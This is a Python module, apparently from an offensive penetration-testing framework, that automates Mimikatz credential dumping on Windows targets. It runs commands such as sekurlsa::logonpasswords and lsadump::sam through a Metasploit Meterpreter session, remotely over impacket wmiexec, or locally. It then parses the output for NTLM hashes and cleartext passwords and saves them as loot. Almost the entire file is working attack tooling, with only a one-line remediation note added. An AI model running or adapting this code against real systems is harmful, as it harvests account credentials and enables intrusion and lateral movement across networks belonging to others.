import os, re, shutil, subprocess
from core import cleanup as Cleanup
from core.colors import Colors

_CHAIN = ["privilege::debug","sekurlsa::logonpasswords","lsadump::sam","lsadump::secrets","kerberos::list","vault::list"]
_EMPTY = "00000000000000000000000000000000"

def _parse(text):
    items, seen = [], set()
    def add(u, d, s, k, src):
        key = ((u or "").lower(), (s or "").lower()[:60])
        if key in seen or not s: return
        seen.add(key); items.append({"user": u, "domain": d, "secret": s, "kind": k, "source": src})
    for block in (text or "").split("Authentication Id"):
        mu = re.search(r"User Name\s*:\s*([^\n]+)", block); md = re.search(r"Domain\s*:\s*([^\n]+)", block)
        u = mu.group(1).strip() if mu else ""; d = md.group(1).strip() if md else ""
        for m in re.finditer(r"\*\s*NTLM\s*:\s*(?:([0-9a-fA-F]{32}):)?([0-9a-fA-F]{32})", block):
            if m.group(2) != _EMPTY: add(u, d, m.group(2), "ntlm", "mimikatz:sekurlsa")
        for m in re.finditer(r"\*\s*Password\s*:\s*([^\n\r]+)", block):
            pw = m.group(1).strip()
            if pw and pw.lower() not in ("none", "(null)"): add(u, d, pw, "password", "mimikatz:sekurlsa")
    for m in re.finditer(r"User\s*:\s*([^\n]+)\n(?:\s*Hash LM\s*:\s*[^\n]*\n)?\s*Hash NTLM\s*:\s*([0-9a-fA-F]{32})", text or ""):
        if m.group(2) != _EMPTY: add(m.group(1).strip(), "(sam)", m.group(2), "ntlm", "mimikatz:sam")
    return items

def _commit(engine, target, items):
    for it in items:
        if engine.loot: engine.loot.add_cred({"user": it["user"], "secret": it["secret"], "kind": it["kind"], "source": it["source"], "domain": it.get("domain",""), "target": target})
        engine.find(title=f"Mimikatz {it['kind']}: {it['user']}", severity="critical", module="mimikatz", target=target, description=f"Extracted {it['kind']} for {it['user']}", evidence=f"{it['user']}:{it['secret'][:60]}", remediation="Rotate creds; enable LSA Protection/Credential Guard.")
    engine.extra_blocks["mimikatz"] = {"target": target, "items": len(items)}

def run(engine, mode, target, session_id=None, auth=None):
    engine.log(f"mimikatz: mode={mode} target={target}")
    if mode == 1:
        if session_id is None: Colors.warn("session id required"); return
        try:
            from modules import msf_rpc
            c = msf_rpc.MSFRPC(engine.cfg)
            if not c.connect(): Colors.err("msf rpc connect failed"); return
            sessions = c.list_sessions()
            info = sessions.get(str(session_id)) or {}
            host = info.get("session_host") or target
            parts = []
            if "meterpreter" in (info.get("type") or "").lower():
                c.run_session_command(session_id, "load kiwi", 60)
                for cmd in _CHAIN:
                    out = c.run_session_command(session_id, f"kiwi_cmd {cmd}", 120)
                    if out: parts.append(out)
            else:
                for cmd in _CHAIN:
                    out = c.run_session_command(session_id, f"shell mimikatz.exe \"{cmd}\" exit", 120)
                    if out: parts.append(out)
            items = _parse("\n".join(parts)); _commit(engine, host, items)
        except Exception as ex:
            Colors.err(f"mimikatz session mode failed: {ex}")
    elif mode == 2:
        if not auth: Colors.warn("auth required"); return
        user, pwd, domain = auth
        try:
            from modules import impacket_tools
            out = impacket_tools.wmiexec(engine, target, user, pwd, domain, extra_args=["cmd /c mimikatz.exe " + " ".join(f'"{c}"' for c in _CHAIN + ["exit"])])
            if out: _commit(engine, target, _parse(out))
            else: Colors.err("mimikatz remote: no output")
        except Exception as ex:
            Colors.err(f"mimikatz remote failed: {ex}")
    elif mode == 3:
        from core import cleanup
        if not cleanup.is_root(): Colors.warn("mimikatz local requires admin"); return
        mk = engine.cfg.resolve_tool("mimikatz") or shutil.which("mimikatz.exe") or shutil.which("mimikatz")
        if not mk:
            pk = shutil.which("pypykatz")
            if not pk: Colors.err("mimikatz.exe/pypykatz not found"); return
            cmd = [pk, "live", "all"]
        else:
            cmd = [mk] + _CHAIN + ["exit"]
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, encoding="utf-8", errors="ignore")
            Cleanup.register(proc)
            out, _ = proc.communicate(timeout=180)
            _commit(engine, target, _parse(out or ""))
        except Exception as ex:
            Colors.err(f"mimikatz local failed: {ex}")
